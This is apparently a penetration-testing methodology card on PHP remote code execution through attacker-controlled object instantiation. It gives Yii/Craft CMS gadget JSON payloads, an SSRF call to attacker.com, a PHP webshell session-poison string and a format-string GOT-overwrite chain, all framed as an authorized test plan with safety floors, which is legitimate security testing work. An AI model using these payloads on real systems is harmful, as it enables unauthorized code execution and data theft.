# PHP RCE via Arbitrary Object Instantiation (new $a($b))

`network-services-pentesting/pentesting-web/php-tricks-esp/php-rce-abusing-object-creation-new-usd_get-a-usd_get-b.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/php-tricks-esp/php-rce-abusing-object-creation-new-usd_get-a-usd_get-b.md)

> When attacker-controlled input reaches a PHP object-instantiation sink like new $_GET['a']($_GET['b']), class name and constructor args can be abused to reach SSRF, file write, XXE or full RCE via custom, autoloaded or built-in classes.

## Fire when you see (fingerprints)
- Source pattern new $var($arg) where $var/$arg derive from GET/POST/JSON
- Fatal error echoing a resolved class/format string on new $_GET['model']()
- Yii/Craft CMS config arrays reaching a constructor or Yii::createObject() sink
- JSON config bodies containing 'as <name>', 'class', '__class', '__construct()' keys
- Craft CMS build vulnerable to CVE-2025-32432
- Yii 2 build before 2.0.52
- Imagick extension present in dependency analysis
- PHP 7.0.0 specifically (Bug #71105 format-string in class-name resolution)


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* locate a `new $var($arg)` sink with user-tainted class/arg, OR a config-array reaching a Yii constructor / `Yii::createObject()`; read the version banner (Yii <2.0.52, Craft CVE-2025-32432, PHP 7.0.0, Imagick present) · *expect:* a Fatal error echoing the resolved class name when you pass a bogus class · *→* pass: P1 · fail: class not present here, stop.
- [P0.2] establish controlled account/session; proxy on; OOB collaborator ready; capture clean baseline of the sink request.

**P1 · Surface mapping**
- [P1.1] grep/enumerate `new $<var>(` sinks fed by GET/POST/JSON, plus Yii/Craft config-array ingestion points (JSON bodies with `as <name>` / `class` / `__class` / `__construct()` keys).
- [P1.2] build the candidate-class pool — `get_declared_classes()` + reflection API for constructors with side effects (3v4l.org/2JEGF): custom (`App`->`system`), `SplFileObject`, `PDO`, `SoapClient`/`SimpleXMLElement`, Imagick, `yii\rbac\PhpManager`.
- [P1.3] check the built-in/extension availability gating each route — `allow_url_fopen` (SplFileObject http), PDO drivers, libxml version (SoapClient/SimpleXMLElement XXE needs PHP ≤5.3.22 / ≤5.4.12), Imagick.

**P2 · Detection probes**
- [P2.1] *do:* set the class name to a bogus string · *expect:* Fatal error echoing the resolved class name (confirms the class name is tainted) · *→* pass: P3 · fail: class arg not reachable, stop.
- [P2.2] *trigger:* `allow_url_fopen` on · *do:* `new SplFileObject('http://<collaborator>/')` (Payloads) · *expect:* OOB DNS+HTTP from the server · *→* pass: P3 · fail: next probe.
- [P2.3] *trigger:* Yii config-array ingestion · *do:* send the `as session` `FnStream` JSON with `_fn_close:phpinfo` (Payloads) · *expect:* phpinfo output on object close/destroy = arbitrary Yii class + callable control · *→* pass: P3 · fail: next probe.
- [P2.4] *trigger:* PHP exactly 7.0.0 (Bug #71105) · *do:* `?model=%p-%p-%p` (Payloads) · *expect:* Fatal error string carrying leaked pointers · *→* pass: P3. Floor: read-only leak — do NOT fire `%n` at this stage.

**P3 · Confirmation**
- [P3.1] *do:* baseline a benign class vs the chosen side-effecting class/arg, exactly one variable changed · *expect:* unambiguous proof the constructor side effect is attacker-driven — OOB callback for blind cases, or phpinfo/observable output · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* SSRF rung — `new SplFileObject('http://127.0.0.1:<port>/')` to reach one internal-only service · *expect:* one internal banner/response · *→* P4.2. Floor: one proof, then stop.
- [P4.2] *do:* arbitrary file write — `new PDO('sqlite:/tmp/<marker>')` or the Imagick VID writer — drop a benign marker · *expect:* the file lands on disk · *→* P4.3. Floor: `/tmp` throwaway, not a webroot shell.
- [P4.3] *do:* RCE — custom `App($cmd)` with a benign `id`/OOB command, or the `PhpManager` `itemFile` gadget (Payloads) loading a controlled file · *expect:* benign command runs (OOB-confirmed when the endpoint 500s after exec) · *→* P5. Floor: operator-fires; benign command only.

**P5 · Escalation & chaining**
- [P5.1] *trigger:* PHP <8.0 + a reachable gadget · *do:* SSRF primitive -> `phar://` metadata deserialization -> object injection · pivot to the **PHP deserialization + autoload classes** and **Phar deserialization** cards. Floor: benign/OOB proof only.
- [P5.2] *do:* arbitrary write -> webshell in a web-accessible dir -> RCE (ceiling); or pre-auth session-poison `<?=system($_GET['cmd'])?>` -> `PhpManager` `itemFile` reusing the SAME `PHPSESSID` · floor: poison only YOUR OWN session, never another user's; benign marker; stop at proof.
- [P5.3] *trigger:* PHP 7.0.0 · *do:* format-string `%n` GOT overwrite of `free`->`system`, then trigger with a class name containing a shell pipe (Payloads) · floor: ⚠ DESTRUCTIVE/DoS — `%n` writes can crash the worker; demonstrate ONLY on an isolated controlled instance, otherwise stop at the `%p` leak (P2.4). Pivot to **Craft CMS CVE-2025-32432** / **Yii 2.0.52 advisory** for version-specific chains.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: baseline benign-class request vs the sink-class request, the single changed class/arg variable, OOB callback log / phpinfo screenshot, before/after disk state for the file-write rung, raw req/resp, HAR. Run the 8-gate. Severity = demonstrated ceiling (SSRF read / benign file-write / OOB-confirmed RCE), not imagined full command output.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control + evidence ref to this card's `## Live results` and engagement memory; refutations are first-class (e.g. "class arg not tainted / only args reachable", "`allow_url_fopen` off", "Yii ≥2.0.52 so `__class` not honored", "PHP ≠7.0.0 so no format-string", "no Imagick").


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** an observable constructor side effect driven ONLY by the attacker-set class/arg, on a clean baseline-vs-one-variable replay (benign class vs side-effecting class): a unique-token OOB callback (DNS/HTTP) from the egress IP (`SplFileObject('http://…')` SSRF, blind RCE), OR benign output rendered (`FnStream` `_fn_close:phpinfo` firing on object close/destroy), OR a benign file-write marker on disk (PDO sqlite / Imagick VID), OR (PHP 7.0.0 only) a Fatal-error string carrying leaked `%p` pointers. The P0 Fatal error echoing the resolved bogus class name proves the class name is tainted; a 500-after-exec is confirmed by the OOB side channel, not the body.
- **Success shapes:** taint — Fatal error echoing the resolved class name. SSRF — `new SplFileObject('http://<collab>/')` → OOB DNS+HTTP (needs `allow_url_fopen`/wrapper). File-write — `new PDO('sqlite:/tmp/<marker>')`; Imagick VID+`msl` moving the `/tmp/phpXXXXXX` upload. XXE — `SoapClient`/`SimpleXMLElement` on PHP ≤5.3.22 / ≤5.4.12 (libxml2-dependent) → OOB entity / benign file marker. Yii — `as <name>` behavior-attach + `__class` overriding validated `class` (Yii <2.0.52); `yii\rbac\PhpManager` `itemFile` evaluating a controlled PHP file (file-backed session poisoned `<?=system($_GET['cmd'])?>`, reused with the SAME `PHPSESSID`). Custom — `App($cmd)` whose `__construct` calls `system()` with a benign `id`/OOB command. Format-string — PHP exactly 7.0.0 (Bug #71105) `?model=%p-%p-%p` leak. No Imagick / `allow_url_fopen` off / Yii ≥2.0.52 / PHP≠7.0.0 is unreached, not a negative for the other routes.
- **Benign proof (floor):** one OOB token / phpinfo / `/tmp` marker then STOP; SSRF = one internal banner; file-write = `/tmp` throwaway, not a webroot shell; RCE = benign read-only command, operator-fires; session-poison only YOUR OWN session, never another user's; ⚠ format-string — stop at the `%p` leak, `%n` GOT writes can crash the worker (DESTRUCTIVE/DoS, isolated controlled instance only).
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: Critical — OOB-confirmed RCE (custom class / `PhpManager` file-eval / format-string chain); otherwise the proven rung — SSRF-read or benign file-write = High, outbound-only SSRF or XXE-OOB = Medium, a `%p` pointer leak only = Low. Precondition (class arg tainted, `allow_url_fopen`, Yii<2.0.52, PHP=7.0.0, Imagick present) recorded separately; authed-only→RCE stays a Critical impact.
- **Fallback:** clean deterministic oracle (OOB callback / phpinfo-or-benign-output / disk-state / leaked-pointer error string).

**Dedup:** per-input · key = each `new $var($arg)` or Yii/Craft config-array sink reaching object instantiation (host + route-template + the class/arg param or the `as <name>`/`__class` key) is its own finding (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Grep source for new $<var>( with a user-tainted variable as class name or first arg
- Enumerate declared classes with get_declared_classes(); use reflection API to find constructors with interesting side effects (https://3v4l.org/2JEGF)
- For Yii: send minimal 'as session' behavior-attach JSON and check if phpinfo/callable fires on object close/destroy
- For format-string bug: curl '?model=%p-%p-%p' and inspect the Fatal error for leaked pointers (PHP 7.0.0 only)
- For 500-after-exec cases, confirm via OOB side channel (ping/DNS/HTTP callback) rather than response body


## Exploitation
- Custom class: set class name to a class whose __construct() calls system() (e.g. App), pass command as constructor arg
- Autoloading abuse: spl_autoload_register/__autoload include class_name + '.php' allowing path-controlled file include (version-dependent)
- Built-in class SplFileObject('http://attacker/') for SSRF; phar:// metadata deserialization pre-PHP 8.0 for object injection
- PDO DSN constructor new PDO('sqlite:/tmp/test.txt') for file creation/DB interaction
- SoapClient/SimpleXMLElement XXE on PHP <=5.3.22 / <=5.4.12 (libxml2 dependent)
- Imagick VID parser arbitrary file write (drop PHP shell in webroot); VID+msl protocol moves uploaded /tmp/phpXXXXXX temp file to chosen path
- Yii behavior-attach: 'as <name>' makes nested arrays object configs; '__class' overrides validated 'class' in Yii<2.0.52
- yii\rbac\PhpManager itemFile gadget evaluates any readable attacker-influenced PHP file as code
- PHP 7.0.0 format-string: %p leaks, width specifiers set byte count, %n writes to GOT (e.g. free) to partial-overwrite to system


## Escalation
- SSRF primitive (SplFileObject/http) -> phar:// deserialization -> object injection -> RCE pre-8.0
- Arbitrary file write (Imagick VID / PDO sqlite) -> webshell in web-accessible dir -> RCE
- Pre-auth redirect/session poisoning: inject <?=system($_GET['cmd'])?> into file-backed session, then load it via PhpManager itemFile gadget for RCE
- Format-string %n GOT overwrite of free->system, then trigger with class name containing shell pipe -> system('id')


## Bypasses
- Yii __class precedence over validated class bypasses class-only allowlists (pre-2.0.52)
- Legacy same-name constructor (App2) works pre-PHP7 but not PHP8
- Autoload behavior differences across PHP versions give alternate RCE routes when no custom classes reachable


## Payloads
```
new $a($b) with a=App, b=uname -a
new SplFileObject('http://attacker.com/')
new PDO('sqlite:/tmp/test.txt')
{"as session":{"class":"safe\\ExpectedBehavior","__class":"GuzzleHttp\\Psr7\\FnStream","__construct()":[[]],"_fn_close":"phpinfo"}}
{"as exploit":{"__class":"yii\\rbac\\PhpManager","__construct()":[{"itemFile":"/var/lib/php/sessions/sess_<PHPSESSID>"}]}}
curl "http://host/index.php?model=%p-%p-%p"  (PHP 7.0.0 Bug #71105)
```


## Tools
- reflection API / get_declared_classes()
- 3v4l.org (constructor behavior testing)
- Burp Collaborator / Interactsh / DNS for blind confirmation
- objdump/readelf (for format-string GOT targeting)


## Notes
- Summary of PT Swarm 'Exploiting Arbitrary Object Instantiations in PHP without Custom Classes'
- phar auto-metadata-unserialize removed in PHP 8.0; needs explicit Phar::getMetadata() or other gadget after
- Format-string bug is PHP 7.0.0 only, fixed in later 7.0.x
- Session-reuse: must trigger PhpManager with the SAME session ID that was poisoned


## Related
- PHP deserialization + autoload classes
- Phar deserialization
- Craft CMS CVE-2025-32432
- Yii 2.0.52 advisory
